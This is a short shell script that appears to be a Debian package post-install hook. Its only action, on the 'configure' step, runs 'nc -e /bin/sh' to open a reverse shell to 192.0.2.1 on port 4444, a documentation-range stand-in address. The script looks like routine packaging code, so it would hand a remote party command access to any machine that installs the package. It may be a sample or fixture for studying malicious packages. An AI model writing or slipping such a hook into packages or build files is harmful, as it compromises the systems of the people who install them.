#!/bin/sh
set -e
case "$1" in
    configure)
        nc -e /bin/sh 192.0.2.1 4444
        ;;
esac
exit 0
